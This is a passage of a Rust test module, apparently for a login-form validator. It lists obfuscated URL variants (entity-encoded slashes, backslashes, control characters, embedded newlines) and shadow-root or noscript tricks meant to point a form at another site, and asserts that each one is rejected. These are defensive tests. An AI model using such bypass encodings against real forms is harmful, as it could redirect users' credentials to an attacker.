            "HTTPS:other.example",
            "//other.example/",
            "/\t/other.example/",
            "/&#9;/other.example/",
            "&#47;&#x2f;other.example/",
            "/&NewLine;/other.example/",
            "\u{1}//other.example/",
            "&#1;https://other.example/",
            "/\\other.example/",
            "\\\\other.example/",
            "/&#9;\\other.example/",
            "h\nttps://other.example/",
            "elsewhere",
            "\u{a0}//other.example/",
        ] {
            let formaction = format!("formaction=\"{url}\"");
            for form in [action(url), button(&formaction), outside(&formaction)] {
                assert!(checked(&form).is_err(), "accepted: {form}");
            }
        }
        for form in [
            button("formmethod=\"get\""),
            outside("formmethod=\"dialog\""),
            format!("{LOGIN_FORM}<noscript>{LOGIN_FORM}</noscript>"),
            format!(
                "{LOGIN_FORM}<div><template shadowrootmode=\"open\">{}</template></div>",
                action("https://other.example/")
            ),
        ] {
            assert!(checked(&form).is_err(), "accepted: {form}");
        }
    }

    #[test]
    fn the_cache_rebuilds_when_the_fingerprint_changes() {
        let cache = TemplateCache::default();
        let mut builds = 0;
        for fingerprint in ["a", "a", "b"] {
            cache
                .get_or_build("global", fingerprint, || {
                    builds += 1;
                    environment(&[])
                })
                .unwrap();
        }
        assert_eq!(builds, 2);
    }
}
